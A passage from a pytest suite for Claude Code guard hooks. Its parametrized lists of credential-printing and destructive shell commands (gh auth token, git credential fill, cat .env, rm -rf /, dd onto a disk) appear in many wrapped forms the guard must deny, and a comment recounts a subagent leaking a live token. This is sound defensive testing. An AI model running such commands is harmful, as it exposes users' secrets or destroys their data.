    r = _guard_in(secret_tree, "cat .env", DEV_HOOKS_GUARD_SECRETS=value)
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_guard_secrets_respects_the_whole_hook_opt_out(secret_tree):
    r = _guard_in(secret_tree, "cat .env", DEV_HOOKS_BASH_GUARD="false")
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_catastrophic_check_still_wins_over_secrets(secret_tree):
    """A command doing both is reported as the destructive one, and denied."""
    r = _guard_in(secret_tree, "cat .env && rm -rf /")
    assert _decision(r) == "deny"


# ── dangerous-command-guard.sh: quote-aware segments ─────────────────────────────────
# The segmenter used to split on ; & | and newlines without honouring quotes, so a
# separator *inside* a quoted string started a new "command": `rg -n "fnox get|bws
# secret get"` became a segment `bws secret get"` and was blocked as a secret read.
# Segments now follow shell quoting: single quotes and quoted heredoc bodies are data,
# while `$(…)` and backticks run even inside double quotes and unquoted heredocs.
QUOTED_MENTIONS = [
    'rg -n "fnox get"',
    'rg -n "fnox get|bws secret get" plugins/',
    "rg -n 'fnox get; gh auth token' .",
    'grep -rn "bws secret list\\|op read" docs/',
    'git commit -m "guard: block fnox get; gh auth token; git credential fill"',
    "git commit -m \"$(printf 'docs\\n\\nexplain why fnox get | head leaks')\"",
    "echo 'never run gh auth token here'",
    'echo "a | fnox get X"',
    # a heredoc body is data, not commands, unless a shell reads it
    "cat > tests/probe.test.sh <<'EOF'\nfnox get X\ngh auth token\ngit credential fill\nEOF",
    "cat > notes.md <<EOF\nfnox get X\nbws secret get abc\nEOF",
    "cat <<-'EOF' > x.sh\n\tgit credential fill\n\tEOF\necho done",
    "python3 - <<'PY'\nprint('gh auth token')\nPY",
    # a comment is not a command
    "ls  # then fnox get X",
]


@pytest.mark.parametrize("command", QUOTED_MENTIONS)
def test_guard_silent_on_quoted_mentions(command, secret_tree):
    r = _guard_in(secret_tree, command)
    assert r.returncode == 0
    assert r.stdout.strip() == "", r.stdout


# ...while the same reads still block wherever they actually run.
REAL_INVOCATIONS = [
    "fnox get X",
    "cd x && fnox get X",
    "echo $(fnox get X)",
    'echo "token: $(fnox get X)"',
    "echo `fnox get X`",
    'curl -H "Authorization: Bearer $(gh auth token)" https://api.github.com',
    "env A=1 fnox get X",
    "A=1 fnox get X",
    "sudo fnox get X",
    "(fnox get X)",
    "{ fnox get X; }",
    "true && fnox get X || true",
    "fnox get X | cat",
    # 2>/dev/null hides stderr only; the value goes to stdout
    "fnox get X 2>/dev/null",
    "cat .env 2>/dev/null",
    "cat < .env",
    "bws secret list -o json 2>/dev/null | jq -r '.[].key'",
    # stderr and the terminal still reach the transcript
    "fnox get X >&2",
    "fnox get X > /dev/stderr",
    # capturing is fine; printing the capture is not
    "TOKEN=$(gh auth token) && echo $TOKEN",
    # wrappers with options of their own
    "sudo -u mick gh auth token",
    "timeout 5 git credential fill",
    "ssh agent-vm gh auth token",
    "ssh -i ~/.ssh/key agent-vm 'git credential fill'",
    # a shell given the command as a string or on stdin runs it
    "bash -c 'fnox get X'",
    'sh -c "gh auth token"',
    "bash -lc 'cd /tmp && bws secret get abc'",
    "eval 'fnox get X'",
    "bash <<'EOF'\nfnox get X\nEOF",
    "ssh host <<EOF\ngh auth token\nEOF",
    # an unquoted heredoc expands $(…) in its body
    "cat <<EOF\ntoken=$(gh auth token)\nEOF",
    # an unbalanced quote falls back to splitting everything
    "fnox get X 'oops",
]


@pytest.mark.parametrize("command", REAL_INVOCATIONS)
def test_guard_denies_real_invocations(command, secret_tree):
    assert _decision(_guard_in(secret_tree, command)) == "deny"


@pytest.mark.parametrize(
    "command",
    [
        "cat .env > /dev/null",
        "cat .env >/dev/null 2>&1",
        "cat .env &>/dev/null",
        "cat .env 1>/dev/null",
        "fnox get X >> /dev/null",
        # into a file: the value never reaches the screen
        "bws secret list -o json > /tmp/s.json",
        "fnox get X > .secret-out",
        # captured into a variable — the non-printing forms the block message points to
        "X=$(fnox get X)",
        "TOKEN=$(gh auth token)",
        "export GH_TOKEN=$(gh auth token)",
        'v=$(fnox get K 2>/dev/null); echo "${v:+resolves} (${#v} chars)"',
        'RAILS_MASTER_KEY="$(cat config/master.key)" bin/rails runner "p 1" >/dev/null',
        # compared by a test, never printed (replayed from a real session)
        'if [ "$(fnox get RAILS_MASTER_KEY 2>/dev/null)" = "$(cat config/master.key)" ]; then echo same; fi',
        '[[ -n "$(gh auth token)" ]] && echo logged-in',
        'test -n "$(git credential fill </tmp/req)" && echo ok',
    ],
)
def test_guard_silent_when_stdout_stays_off_screen(command, secret_tree):
    r = _guard_in(secret_tree, command)
    assert r.stdout.strip() == "", r.stdout


@pytest.mark.parametrize(
    "command",
    ['bash -c "rm -rf /"', "sh -c 'cd /tmp; rm -rf ~'", "bash <<'EOF'\nrm -rf /\nEOF"],
)
def test_guard_denies_catastrophic_inside_a_shell_string(command):
    assert _decision(_guard(command)) == "deny"


# A runner hands its command to another shell or process: a container, a pod, a VM, a
# repeating `watch`, a `script` recording. The guard follows it there as it does `ssh`.
RUNNER_INVOCATIONS = [
    "docker exec web gh auth token",
    "docker exec -it -u root -e A=1 web fnox get X",
    "docker exec web sh -c 'git credential fill'",
    "docker container exec web gh auth token",
    "docker compose exec -T app fnox get X",
    "docker --context prod exec web gh auth token",
    "podman exec web gh auth token",
    "kubectl exec pod -- gh auth token",
    "kubectl -n prod exec -it pod -c app -- sh -c 'fnox get X'",
    "kubectl exec deploy/api --container app -- bws secret get abc",
    "incus exec vm -- gh auth token",
    "incus exec vm --env A=1 -- bash -c 'fnox get X'",
    "lxc exec vm -- git credential fill",
    "watch gh auth token",
    "watch -n 5 'fnox get X'",
    "watch -x gh auth token",
    "script -q -c 'gh auth token' /dev/null",
    "script -qc 'fnox get X'",
    "script --command 'git credential fill' /tmp/log",
]


@pytest.mark.parametrize("command", RUNNER_INVOCATIONS)
def test_guard_follows_commands_into_runners(command, secret_tree):
    assert _decision(_guard_in(secret_tree, command)) == "deny"


@pytest.mark.parametrize(
    "command",
    [
        "kubectl exec pod -- rm -rf /",
        "watch 'rm -rf ~'",
        "script -c 'rm -rf /'",
        "docker exec web dd if=/dev/zero of=/dev/sda",
    ],
)
def test_guard_denies_catastrophic_inside_a_runner(command):
    assert _decision(_guard(command)) == "deny"


RUNNER_SILENT = [
    "docker exec web ls -la",
    "docker exec -it web bash",
    "docker ps",
    "docker logs web",
    "kubectl exec pod -- cat /etc/hostname",
    "kubectl get pods -n prod",
    "incus exec vm -- systemctl status nginx",
    "watch -n 1 git status",
    "script -q /dev/null",
    # the runner's own stdout goes to a file, so the inner command's does too
    "docker exec web gh auth token > /tmp/token",
    "kubectl exec pod -- fnox get X >/dev/null",
    # mentioning a runner is not running one
    "rg -n 'docker exec web gh auth token' .",
    'git commit -m "guard: follow kubectl exec -- gh auth token"',
]


@pytest.mark.parametrize("command", RUNNER_SILENT)
def test_guard_silent_on_harmless_runner_commands(command, secret_tree):
    r = _guard_in(secret_tree, command)
    assert r.stdout.strip() == "", r.stdout


# ── dangerous-command-guard.sh: credential probes ────────────────────────────────────
# On 2026-10-02 a review subagent ran `git credential fill` with PATH=/usr/bin:/bin to
# test a "gh missing" case. /usr/bin/gh, logged in, was the credential helper, so a live
# gho_ token printed into the transcript and had to be revoked. A credential helper's
# `get` and gh's token commands print the password; these are blocked like `bws secret
# get`. Commands here are only ever fed to the guard as hook input, never run.
CREDENTIAL_PROBES = [
    "git credential fill",
    "printf 'protocol=https\\nhost=github.com\\n\\n' | PATH=/usr/bin:/bin git credential fill",
    "echo url=https://github.com | git credential fill",
    "git -c credential.helper= credential fill",
    "git -C repo credential fill </tmp/req",
    "cd repo && git credential fill <<<'url=https://github.com'",
    "git credential-manager get",
    "git credential-store --file ~/.git-credentials get",
    "git credential-cache get",
    "git-credential-agent-github get",
    "/usr/local/bin/git-credential-agent-github get </tmp/req",
    "gh auth token",
    "gh auth token --hostname github.com",
    "gh auth token -h github.com -u mick",
    "GH_HOST=github.com gh auth token",
    "gh auth status -t",
    "gh auth status --show-token",
    "gh auth status --hostname github.com -t",
    "gh auth git-credential get",
    "echo 'host=github.com' | gh auth git-credential get",
    "secret-tool lookup service github",
    "secret-tool search --all service github",
    "security find-generic-password -s github -w",
    "security find-internet-password -s github.com -g",
    "cat ~/.git-credentials",
    "cat $HOME/.git-credentials",
    "cat ~/.config/gh/hosts.yml",
    "head -5 $HOME/.config/gh/hosts.yml",
    'bash -c "git credential fill"',
    # other CLIs' token printers
    "glab auth status -t",
    "glab auth status --hostname gitlab.com --show-token",
    "az account get-access-token",
    "az account get-access-token --resource https://vault.azure.net",
    "gcloud auth print-access-token",
    "gcloud auth print-identity-token --audiences=https://x",
    "gcloud auth application-default print-access-token",
    "docker-credential-desktop get",
    "echo https://index.docker.io/v1/ | docker-credential-pass get",
    "/usr/local/bin/docker-credential-osxkeychain get </tmp/req",
    "cat ~/.docker/config.json",
    # inline isolation is not trusted: a repo's own .git/config, an absolute-path
    # helper, and the desktop keyring all survive these variables.
    (
        "HOME=$(mktemp -d) GH_CONFIG_DIR=/tmp/x GIT_CONFIG_GLOBAL=/dev/null "
        "GIT_CONFIG_NOSYSTEM=1 GH_TOKEN= git credential fill"
    ),
]


@pytest.fixture
def credential_tree(secret_tree):
    repo, home = secret_tree
    for rel in [
        ".git-credentials",
        ".config/gh/hosts.yml",
        ".config/gh/config.yml",
        ".docker/config.json",
        ".docker/daemon.json",
    ]:
        f = home / rel
        f.parent.mkdir(parents=True, exist_ok=True)
        f.write_text("x\n")
    return repo, home


@pytest.mark.parametrize("command", CREDENTIAL_PROBES)
def test_guard_denies_credential_probes(command, credential_tree):
    r = _guard_in(credential_tree, command)
    assert r.returncode == 0
    assert _decision(r) == "deny", r.stdout
    reason = json.loads(r.stdout)["hookSpecificOutput"]["permissionDecisionReason"]
    assert reason.startswith("BLOCKED: dev-hooks guard — ")
    assert "transcript" in reason


@pytest.mark.parametrize(
    "command",
    ["git credential fill", "gh auth token", "git-credential-agent-github get"],
)
def test_guard_credential_block_names_the_isolated_route(command, credential_tree):
    reason = json.loads(_guard_in(credential_tree, command).stdout)[
        "hookSpecificOutput"
    ]["permissionDecisionReason"]
    for needle in ["GIT_CONFIG_GLOBAL=/dev/null", "GH_CONFIG_DIR", "fake `gh`"]:
        assert needle in reason


CREDENTIAL_SILENT = [
    # approve/reject/store/erase read a credential from stdin and print nothing
    "git credential approve",
    "git credential reject </tmp/cred",
    "git credential-store store",
    "git credential-cache exit",
    "gh auth git-credential store",
    "gh auth git-credential erase",
    "secret-tool store --label x service y",
    "secret-tool clear service y",
    # public key listings and masked status
    "ssh-add -l",
    "ssh-add -L",
    "gh auth status",
    "gh auth status --hostname github.com",
    "gh auth login --web",
    "gh auth setup-git",
    # configuration, not credentials
    "git config --global credential.helper",
    "git config --get-all credential.https://github.com.helper",
    "cat ~/.config/gh/config.yml",
    # talking about it
    'rg -n "git credential fill|gh auth token" .',
    "git log --grep 'credential fill'",
    'git commit -m "guard: block git credential fill"',
    # stdout discarded
    "gh auth token >/dev/null",
    # the other CLIs' status and login, masked or credential-free
    "glab auth status",
    "glab auth login",
    "az account show",
    "az login",
    "gcloud auth list",
    "gcloud auth login",
    "docker-credential-desktop list",
    "docker-credential-pass store </tmp/cred",
    "cat ~/.docker/daemon.json",
]


@pytest.mark.parametrize("command", CREDENTIAL_SILENT)
def test_guard_silent_on_credential_neighbours(command, credential_tree):
    r = _guard_in(credential_tree, command)
    assert r.returncode == 0
    assert r.stdout.strip() == "", r.stdout


# ── dcg-guard.sh (PreToolUse Bash) ───────────────────────────────────────────────────
# A stub `dcg` on PATH stands in for the real binary, so CI needs no dcg installed.
DCG_PAYLOAD = {
    "tool_input": {"command": "psql -c 'DROP TABLE users'"},
    "session_id": "d1",
}
DCG_REASON = "BLOCKED by dcg\n\nRule: database.postgresql:drop-table"


def _path_without_dcg():
    return os.pathsep.join(
        d
        for d in os.environ.get("PATH", "").split(os.pathsep)
        if d and not os.access(os.path.join(d, "dcg"), os.X_OK)
    )


def _dcg(tmp_path, stub_body=None, **env_overrides):
    """Run dcg-guard.sh with a stub dcg (a shell body; it saves its stdin to `seen`) on
    PATH, or with none at all when stub_body is None."""
    path = _path_without_dcg()
    if stub_body is not None:
        bin_dir = tmp_path / "bin"
        bin_dir.mkdir(exist_ok=True)
        stub = bin_dir / "dcg"
        stub.write_text(f'#!/bin/bash\ncat >"{tmp_path}/seen"\n{stub_body}\n')
        stub.chmod(0o755)
        path = f"{bin_dir}{os.pathsep}{path}"
    env_overrides.setdefault("DEV_HOOKS_DCG", None)
    return run_hook(
        "dcg-guard.sh",
        stdin=json.dumps(DCG_PAYLOAD),
        env=base_env(PATH=path, **env_overrides),
    )


def _dcg_says(decision):
    out = {
        "hookSpecificOutput": {
            "hookEventName": "PreToolUse",
            "permissionDecision": decision,
            "permissionDecisionReason": DCG_REASON,
            "ruleId": "database.postgresql:drop-table",
        }
    }
    return f"printf '%s\\n' {json.dumps(json.dumps(out))}"


def test_dcg_guard_silent_without_dcg(tmp_path):
    r = _dcg(tmp_path)
    assert r.returncode == 0, r.stderr
    assert r.stdout == ""


@pytest.mark.parametrize("value", ["false", "off", "0"])
def test_dcg_guard_opt_out(tmp_path, value):
    r = _dcg(tmp_path, _dcg_says("deny"), DEV_HOOKS_DCG=value)
    assert r.returncode == 0
    assert r.stdout == ""
    assert not (tmp_path / "seen").exists(), "dcg ran despite the opt-out"


def test_dcg_guard_relays_a_deny(tmp_path):
    r = _dcg(tmp_path, _dcg_says("deny"))
    assert r.returncode == 0, r.stderr
    out = json.loads(r.stdout)["hookSpecificOutput"]
    assert out["permissionDecision"] == "deny"
    assert out["permissionDecisionReason"] == DCG_REASON
    assert json.loads((tmp_path / "seen").read_text()) == DCG_PAYLOAD


def test_dcg_guard_silent_when_dcg_is(tmp_path):
    r = _dcg(tmp_path, "exit 0")
    assert r.returncode == 0
    assert r.stdout == ""


def test_dcg_guard_never_relays_allow(tmp_path):
    # An `allow` would skip the person's own permission rules.
    r = _dcg(tmp_path, _dcg_says("allow"))
    assert r.returncode == 0
    assert r.stdout == ""


def test_dcg_guard_passes_a_failing_exit_through(tmp_path):
    r = _dcg(tmp_path, "echo 'dcg: blocked' >&2; exit 2")
    assert r.returncode == 2
    assert "dcg: blocked" in r.stderr


def test_dcg_guard_turns_off_dcg_self_heal(tmp_path):
    # dcg's self-heal (on by default) writes its own hook into ~/.claude/settings.json
    # whenever it runs as a Claude hook, so every command would then be checked twice.
    r = _dcg(tmp_path, f'printf %s "${{DCG_NO_SELF_HEAL-unset}}" >"{tmp_path}/heal"')
    assert r.returncode == 0, r.stderr
    assert (tmp_path / "heal").read_text() == "1"


# ── big-change-reminder.sh (Stop) ────────────────────────────────────────────────────
BIG_CHANGE_SENTINEL = "[big-change] large unreviewed change this session"


def _big_change_env(**overrides):
    # Force the thresholds to 1 so a single tiny untracked file trips them deterministically.
    base = {"DEV_HOOKS_BIG_CHANGE_FILES": "1", "DEV_HOOKS_BIG_CHANGE_LINES": "1"}
    base.update(overrides)
    return base_env(**base)


def test_big_change_silent_outside_git(tmp_path):
    r = run_hook(
        "big-change-reminder.sh",
        cwd=tmp_path,
        stdin=_own_payload(tmp_path),
    )
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_big_change_silent_under_threshold(tmp_path):
    init_git_repo(tmp_path)
    (tmp_path / "a.txt").write_text("one line\n")  # tiny change, default thresholds
    r = run_hook(
        "big-change-reminder.sh",
        cwd=tmp_path,
        stdin=_own_payload(tmp_path),
    )
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_big_change_fires_over_threshold(tmp_path):
    init_git_repo(tmp_path)
    (tmp_path / "a.txt").write_text("x\n")
    r = run_hook(
        "big-change-reminder.sh",
        cwd=tmp_path,
        stdin=_own_payload(tmp_path),
        env=_big_change_env(),
    )
    assert stop_blocked(r)
    assert_json_with(r.stdout, "[big-change]")


def test_big_change_counts_files_inside_untracked_dirs(tmp_path):
    # git status --porcelain collapses an untracked directory into a single entry;
    # the file threshold must still count the files inside it.
    init_git_repo(tmp_path)
    sub = tmp_path / "newdir"
    sub.mkdir()
    for i in range(3):
        (sub / f"f{i}.txt").write_text("x\n")
    r = run_hook(
        "big-change-reminder.sh",
        cwd=tmp_path,
        stdin=_own_payload(tmp_path),
        env=_big_change_env(
            DEV_HOOKS_BIG_CHANGE_FILES="3", DEV_HOOKS_BIG_CHANGE_LINES="9999"
        ),
    )
    assert stop_blocked(r)
    assert_json_with(r.stdout, "[big-change]")


def _big_change_dirty(tmp_path, *, touched_now=(), staged_new=(), wrote=(), cwd=""):
    # page.md, sub/other.md: dirt from an earlier session, mtime before the start
    run = init_git_repo(tmp_path)
    (tmp_path / "sub").mkdir()
    for name in ("page.md", "sub/other.md"):
        (tmp_path / name).write_text("old\n")
    run("add", "-A")
    old = {
        "GIT_AUTHOR_DATE": "2020-01-01T00:00:00Z",
        "GIT_COMMITTER_DATE": "2020-01-01T00:00:00Z",
    }
    subprocess.run(
        ["git", "commit", "-qm", "earlier"],
        cwd=tmp_path,
        check=True,
        env={**os.environ, **old},
    )
    for name in ("page.md", "sub/other.md"):
        (tmp_path / name).write_text("edited in an earlier session\n")
        os.utime(
            tmp_path / name, (1590000000, 1590000000)
        )  # 2020-05, before the session
    for name in touched_now:
        (tmp_path / name).write_text("edited this session\n")
    for name in staged_new:
        (tmp_path / name).write_text("generated\n")
        run("add", name)
    start = json.dumps({"type": "user", "timestamp": "2021-01-01T00:00:00.000Z"})
    writes = [line for line in _wrote_all(tmp_path) if any(n in line for n in wrote)]
    transcript = make_transcript(
        tmp_path.parent / f"{tmp_path.name}.jsonl", extra_lines=[start, *writes]
    )
    return run_hook(
        "big-change-reminder.sh",
        cwd=tmp_path / cwd,
        stdin=json.dumps({"transcript_path": str(transcript)}),
        env=_big_change_env(),
    )  # fmt: skip


def test_big_change_silent_for_dirt_an_earlier_session_left(tmp_path):
    r = _big_change_dirty(tmp_path)
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


@pytest.mark.parametrize(
    "case",
    [
        {"touched_now": ("page.md",), "wrote": ("page.md",)},
        # porcelain paths are relative to the repo root, not to a subdirectory cwd
        {"touched_now": ("page.md",), "wrote": ("page.md",), "cwd": "sub"},
    ],
    ids=["write-call", "from-subdir"],
)
def test_big_change_fires_when_session_touched_the_dirt(tmp_path, case):
    r = _big_change_dirty(tmp_path, **case)
    assert stop_blocked(r)
    assert_json_with(r.stdout, "[big-change]")


@pytest.mark.parametrize(
    "case",
    [
        # sed, a formatter or a codemod: a new mtime, but in a shared checkout another
        # session's sed looks the same, and no record says whose it was
        {"touched_now": ("page.md",)},
        # a scaffold followed by `git add -A`
        {"staged_new": ("gen.rb",)},
    ],
    ids=["bash-edit", "staged-scaffold"],
)
def test_big_change_silent_for_changes_no_write_call_made(tmp_path, case):
    r = _big_change_dirty(tmp_path, **case)
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_big_change_silent_with_plan_in_progress(tmp_path):
    init_git_repo(tmp_path)
    (tmp_path / "a.txt").write_text("x\n")
    plan = tmp_path / ".claude" / "current_plan.md"
    plan.parent.mkdir()
    plan.write_text("# plan\n")
    r = run_hook(
        "big-change-reminder.sh",
        cwd=tmp_path,
        stdin=_own_payload(tmp_path),
        env=_big_change_env(),
    )
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_big_change_silent_when_opted_out(tmp_path):
    init_git_repo(tmp_path)
    (tmp_path / "a.txt").write_text("x\n")
    r = run_hook(
        "big-change-reminder.sh",
        cwd=tmp_path,
        stdin=_own_payload(tmp_path),
        env=_big_change_env(DEV_HOOKS_BIG_CHANGE="false"),
    )
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_big_change_silent_when_already_prompted(tmp_path):
    init_git_repo(tmp_path)
    (tmp_path / "a.txt").write_text("x\n")
    transcript = make_transcript(
        tmp_path / "t.jsonl", human_turns=1, extra_lines=[BIG_CHANGE_SENTINEL]
    )
    r = run_hook(
        "big-change-reminder.sh",
        cwd=tmp_path,
        stdin=json.dumps({"transcript_path": str(transcript)}),
        env=_big_change_env(),
    )
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


# ── end-report-reminder.sh (Stop) + the end-report footer ───────────────────────────
REPORT = "Status: Done.\n**Changed:** the hook.\n**Your move:** nothing."


def _turn(tools=(), prompt="do the thing"):
    """A human prompt, then one assistant tool call (and its result) per name in `tools`."""
    lines = [{"type": "user", "message": {"role": "user", "content": prompt}}]
    for i, name in enumerate(tools):
        lines.append(
            {
                "type": "assistant",
                "message": {
                    "role": "assistant",
                    "content": [
                        {"type": "tool_use", "id": f"t{i}", "name": name, "input": {}}
                    ],
                },
            }
        )
        lines.append(
            {
                "type": "user",
                "message": {
                    "role": "user",
                    "content": [
                        {"type": "tool_result", "tool_use_id": f"t{i}", "content": "ok"}
                    ],
                },
            }
        )
    return lines


STOP_FEEDBACK = {
    "type": "user",
    "isMeta": True,
    "message": {"role": "user", "content": "Stop hook feedback:\n[x] do y"},
}


def _end_report(tmp_path, lines, last, *, active=False, session="er", **env):
    transcript = tmp_path / "t.jsonl"
    transcript.write_text("\n".join(json.dumps(x) for x in lines) + "\n")
    payload = {"transcript_path": str(transcript), "session_id": session}
    if last is not None:
        payload["last_assistant_message"] = last
    if active:
        payload["stop_hook_active"] = True
    overrides = {
        "TMPDIR": str(tmp_path),
        "CLAUDE_CODE_ENTRYPOINT": None,
        "DEV_HOOKS_ORCHESTRATED": None,
    }
    overrides.update(env)
    return run_hook(
        "end-report-reminder.sh", stdin=json.dumps(payload), env=base_env(**overrides)
    )


def _reason(r):
    return json.loads(r.stdout)["reason"]


def test_end_report_silent_on_a_turn_without_work(tmp_path):
    r = _end_report(tmp_path, _turn(["Bash"] * 3), "Here's the answer.")
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_end_report_fires_on_an_editing_turn_without_the_report(tmp_path):
    r = _end_report(tmp_path, _turn(["Read", "Edit"]), "I fixed it.")
    assert stop_blocked(r)
    first = _reason(r).splitlines()[0]
    assert first.startswith("[end-report]")
    assert "did not update the session brief" in first
    assert "Waiting on Mick" in first and "plain prose" in first


def _wrote(path, tool="Write"):
    return {
        "type": "assistant",
        "message": {
            "role": "assistant",
            "content": [
                {
                    "type": "tool_use",
                    "id": "b",
                    "name": tool,
                    "input": {"file_path": path, "content": "## State now\nx"},
                }
            ],
        },
    }


@pytest.mark.parametrize(
    "path,tool",
    [
        ("/tmp/claude-501/s/abc/scratchpad/brief-pane.md", "Write"),
        ("/repo/.claude/briefs/pane.md", "Edit"),
    ],
)
def test_end_report_passes_when_the_turn_wrote_the_brief(tmp_path, path, tool):
    r = _end_report(tmp_path, _turn(["Edit"]) + [_wrote(path, tool)], "PR is open.")
    assert r.stdout.strip() == ""


def test_end_report_needs_the_brief_written_this_turn(tmp_path):
    brief = "/tmp/claude-501/s/abc/scratchpad/brief-pane.md"
    earlier = _turn(["Edit"], prompt="earlier") + [_wrote(brief)]
    assert stop_blocked(_end_report(tmp_path, earlier + _turn(["Edit"]), "Done."))
    # Not a brief: a note in the scratchpad, or a brief written by a subagent.
    other = _turn(["Edit"]) + [_wrote("/tmp/claude-501/s/abc/scratchpad/notes.md")]
    assert stop_blocked(_end_report(tmp_path, other, "Done.", session="er2"))
    sidechain = {**_wrote(brief), "isSidechain": True}
    r = _end_report(tmp_path, _turn(["Edit"]) + [sidechain], "Done.", session="er3")
    assert stop_blocked(r)
    # A write that failed (denied, an Edit that matched nothing) wrote no brief.
    failed = {
        "type": "user",
        "message": {
            "role": "user",
            "content": [{"type": "tool_result", "tool_use_id": "b", "is_error": True}],
        },
    }
    lines = _turn(["Edit"]) + [_wrote(brief, "Edit"), failed]
    assert stop_blocked(_end_report(tmp_path, lines, "Done.", session="er4"))


BRIEF = "/tmp/claude-501/s/abc/scratchpad/brief-pane.md"


def test_end_report_fires_on_a_long_turn_in_a_session_with_a_brief(tmp_path):
    earlier = _turn(["Edit"], prompt="earlier") + [_wrote(BRIEF)]
    r = _end_report(tmp_path, earlier + _turn(["Bash"] * 10), "Research done.")
    assert stop_blocked(r)


def test_end_report_lets_a_research_turn_pass_in_a_session_with_no_brief(tmp_path):
    # A turn that did no work needs no brief: reading only, and no brief to keep current.
    r = _end_report(tmp_path, _turn(["Bash"] * 12), "Research done.")
    assert r.stdout.strip() == ""
    # Writing the brief is no work of its own that owes another brief.
    lines = _turn(["Read"]) + [_wrote(BRIEF)]
    assert _end_report(tmp_path, lines, "Noted.", session="er2").stdout.strip() == ""


def _stale_brief(tmp_path, waiting):
    brief = tmp_path / "scratchpad" / "brief-er.md"
    brief.parent.mkdir(exist_ok=True)
    brief.write_text(f"## State now\nx\n## Waiting on Mick\n{waiting}\n")
    return _turn(["Edit"], prompt="earlier") + [_wrote(str(brief))]


def test_end_report_fires_when_a_turn_acts_on_a_brief_that_still_asks(tmp_path):
    # Mick answered in chat; the turn acted (one Bash) but left the brief's ask standing.
    earlier = _stale_brief(tmp_path, "1. Merge the PR?")
    r = _end_report(tmp_path, earlier + _turn(["Read", "Bash"]), "Merged.")
    assert stop_blocked(r)
    assert "did not update the session brief" in _reason(r).splitlines()[0]


def test_end_report_lets_a_question_turn_pass_on_a_brief_that_still_asks(tmp_path):
    earlier = _stale_brief(tmp_path, "1. Merge the PR?")
    lines = earlier + _turn(["Read", "Grep", "Glob", "ToolSearch"])
    assert _end_report(tmp_path, lines, "It reads the file.").stdout.strip() == ""
    # Nothing waits: acting on the brief owes no update below the threshold.
    earlier = _stale_brief(tmp_path, "- none")
    r = _end_report(tmp_path, earlier + _turn(["Bash"]), "Ran.", session="er2")
    assert r.stdout.strip() == ""


def test_end_report_threshold_is_tunable(tmp_path):
    earlier = _turn(["Edit"], prompt="earlier") + [_wrote(BRIEF)]
    r = _end_report(
        tmp_path,
        earlier + _turn(["Bash"] * 3),
        "Done.",
        DEV_HOOKS_END_REPORT_TOOLS="3",
    )
    assert stop_blocked(r)


def test_end_report_counts_only_this_turn(tmp_path):
    lines = _turn(["Edit"] * 4, prompt="earlier") + _turn(["Bash"], prompt="now")
    r = _end_report(tmp_path, lines, "Here's the answer.")
    assert r.stdout.strip() == ""


def test_end_report_stop_feedback_continues_the_turn(tmp_path):
    lines = _turn(["Edit"]) + [STOP_FEEDBACK] + _turn([], prompt="")[1:]
    r = _end_report(tmp_path, lines, "Saved one memory.")
    assert stop_blocked(r)


@pytest.mark.parametrize(
    "last",
    [
        REPORT,
        "Changed: a.py\nYour move: nothing",
        "**Changed this turn:**\n- a.py\n\n**Your move**: answer the question",
        "## Changed\n- a.py\n\n## Your move\nmerge it",
        "**What I changed this session:**\n| a | b |\n- **Your move:** nothing",
    ],
)
def test_end_report_accepts_the_report_forms(tmp_path, last):
    # The shortcut for sessions that predate the brief: the old labels still pass.
    r = _end_report(tmp_path, _turn(["Edit"]), last)
    assert r.stdout.strip() == ""


def test_end_report_old_labels_pass_only_together(tmp_path):
    r = _end_report(tmp_path, _turn(["Edit"]), "**Changed:** a.py\nAll done.")
    assert stop_blocked(r)


def test_end_report_a_sentence_is_not_the_line(tmp_path):
    r = _end_report(
        tmp_path, _turn(["Edit"]), "Changed the hook so it fires.\nYour move is easy."
    )
    assert stop_blocked(r)


def _said(text):
    return {
        "type": "assistant",
        "message": {"role": "assistant", "content": [{"type": "text", "text": text}]},
    }


def test_end_report_takes_one_line_after_this_turns_report(tmp_path):
    # A Stop block that changed nothing gets one line saying so, not the report again.
    line = "No change since the report above."
    lines = _turn(["Edit"]) + [_said(REPORT), STOP_FEEDBACK, _said(line)]
    assert _end_report(tmp_path, lines, line, active=True).stdout.strip() == ""


def test_end_report_one_line_needs_this_turns_report(tmp_path):
    line = "No change since the report above."
    earlier = _turn(["Edit"], prompt="earlier") + [_said(REPORT)]
    r = _end_report(tmp_path, earlier + _turn(["Edit"], prompt="now"), line)
    assert stop_blocked(r)
    # More than one line after the report has to be the report.
    lines = _turn(["Edit"]) + [_said(REPORT), STOP_FEEDBACK]
    two = "Saved a memory.\nIt covers X."
    assert stop_blocked(_end_report(tmp_path, lines, two, active=True, session="er2"))


def test_end_report_checks_a_forced_continuation_once(tmp_path):
    turn = _turn(["Edit"])
    assert stop_blocked(_end_report(tmp_path, turn, "Saved a memory.", active=True))
    assert _end_report(tmp_path, turn, "Still no report.", active=True).stdout == ""
    # The next natural stop re-arms it.
    assert stop_blocked(_end_report(tmp_path, turn, "No report."))


def test_end_report_silent_when_headless(tmp_path):
    for entrypoint in ("sdk-cli", "sdk-py", "sdk-ts"):
        r = _end_report(
            tmp_path, _turn(["Edit"]), "Done.", CLAUDE_CODE_ENTRYPOINT=entrypoint
        )
        assert r.stdout.strip() == "", entrypoint


def test_end_report_fires_in_the_editor_and_terminal(tmp_path):
    for entrypoint in ("claude-vscode", "cli", "claude-desktop"):
        r = _end_report(
            tmp_path,
            _turn(["Edit"]),
            "Done.",
            session=entrypoint,
            CLAUDE_CODE_ENTRYPOINT=entrypoint,
        )
        assert stop_blocked(r), entrypoint


def test_end_report_silent_when_opted_out(tmp_path):
    r = _end_report(tmp_path, _turn(["Edit"]), "Done.", DEV_HOOKS_END_REPORT="false")
    assert r.stdout.strip() == ""


def test_end_report_silent_without_a_last_message(tmp_path):
    r = _end_report(tmp_path, _turn(["Edit"]), None)
    assert r.stdout.strip() == ""


def _footer(path, name):
    return re.search(rf"^{name}='(.+?)'$", path.read_text(), re.MULTILINE).group(1)


def _canon_footer():
    return _footer(HOOKS / "lib" / "reminder-common.sh", "REMINDER_END_REPORT_FOOTER")


def test_end_report_footers_match():
    # The writing plugin can't source dev-hooks' lib, and the mod adds the footer once to
    # its merged block; a drifted copy asks for a different report without erroring.
